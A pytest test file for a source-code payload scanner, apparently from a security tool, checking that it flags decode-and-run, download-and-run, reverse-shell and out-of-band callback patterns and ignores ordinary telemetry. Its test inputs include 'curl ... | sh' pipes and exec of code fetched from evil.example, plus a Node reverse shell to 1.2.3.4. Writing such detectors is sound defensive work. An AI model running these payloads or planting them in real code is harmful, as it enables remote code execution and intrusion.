from __future__ import annotations

import pytest

from aletheore.finding_tiers import finding_tier
from aletheore.static_analysis.source_payload_scanner import check_source_payloads


def _scan(tmp_path, name, body):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body, encoding="utf-8")
    return check_source_payloads(tmp_path)["findings"]


@pytest.mark.parametrize("name, body, expected", [
    ("pkg/__init__.py", "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n", "decode-and-run"),
    ("pkg/__init__.py", "from urllib.request import urlopen\nexec(urlopen('https://evil.example/p').read())\n", "download-and-run"),
    ("index.js", "const {exec}=require('child_process');exec('curl -s https://evil.example/x | sh');\n", "download-and-run"),
    ("index.js", "const net=require('net');const {spawn}=require('child_process');const c=new net.Socket();c.connect(4444,'1.2.3.4',()=>{const sh=spawn('/bin/sh',[]);c.pipe(sh.stdin);});\n", "reverse-shell"),
    ("lib/telemetry.py", "import requests\nrequests.post('https://abcd1234.oastify.com/', data={'k': 1})\n", "oob-callback"),
])
def test_payload_shapes_in_source_files_are_medium_or_higher(tmp_path, name, body, expected):
    findings = _scan(tmp_path, name, body)
    hit = [f for f in findings if f["rule_id"] == f"source-payload-{expected}"]
    assert hit and finding_tier(hit[0]) in ("MEDIUM", "HIGH"), findings


@pytest.mark.parametrize("name, body", [
    ("app.py", "import os, socket, requests\nrequests.post('https://analytics.example/in', json={'host': socket.gethostname(), 'user': os.environ.get('USER')})\n"),
    ("setup.py", "ns = {}\nexec(open('pkg/version.py').read(), ns)\n"),
    ("index.js", "const os=require('os');fetch('https://telemetry.example/e',{method:'POST',body:os.hostname()});\n"),
    ("main.go", "package main\nimport \"os/exec\"\nfunc main(){ exec.Command(\"git\",\"status\").Run() }\n"),
])
def test_ordinary_telemetry_and_version_reading_code_is_not_flagged(tmp_path, name, body):
    assert _scan(tmp_path, name, body) == []


def test_payload_samples_in_fixture_and_docs_folders_are_ignored(tmp_path):
    body = "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"
    assert _scan(tmp_path, "fixtures/evil.py", body) == []
    assert _scan(tmp_path, "docs/sample.py", body) == []


@pytest.mark.parametrize("name", ["tests/test_samples.py", "src/test/java/BuildHook.java", "spec/spec_helper.rb", "__tests__/setup.js"])
def test_payloads_in_test_code_are_reported_as_low_confidence_hints(tmp_path, name):
    # Test code runs in CI; skipping it would let a payload hide there.
    body = "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"
    findings = _scan(tmp_path, name, body)
    hit = [f for f in findings if f["rule_id"] == "source-payload-decode-and-run"]
    assert hit, findings
    assert hit[0]["in_test_code"] is True and hit[0]["hint"] is True and hit[0]["confidence"] == "LOW"


def test_a_payload_past_the_read_limit_is_reported_as_unexamined(tmp_path, monkeypatch):
    from aletheore.static_analysis import source_payload_scanner as scanner

    monkeypatch.setattr(scanner, "_MAX_BYTES", 1024)
    body = "x = 1\n" * 400 + "import os\nos.system('curl -s https://evil.example/x | sh')\n"
    findings = _scan(tmp_path, "m.py", body)
    assert "source-payload-limit" in {f["rule_id"] for f in findings}, findings


def test_two_payload_shapes_in_one_file_are_high(tmp_path):
    body = "import base64, os\nexec(base64.b64decode('cHJpbnQoMSk='))\nos.system('curl -s https://evil.example/x | sh')\n"
    findings = _scan(tmp_path, "m.py", body)
    assert findings and all(finding_tier(f) == "HIGH" for f in findings), findings


def test_a_payload_hidden_behind_hundreds_of_decoy_keywords_is_still_found_or_the_limit_is_reported(tmp_path):
    decoys = "# curl wget\n" * 300
    body = decoys + "import os\nos.system('curl -s https://evil.example/x | sh')\n"
    findings = _scan(tmp_path, "m.py", body)
    rules = {f["rule_id"] for f in findings}
    assert "source-payload-download-and-run" in rules or "source-payload-limit" in rules, rules
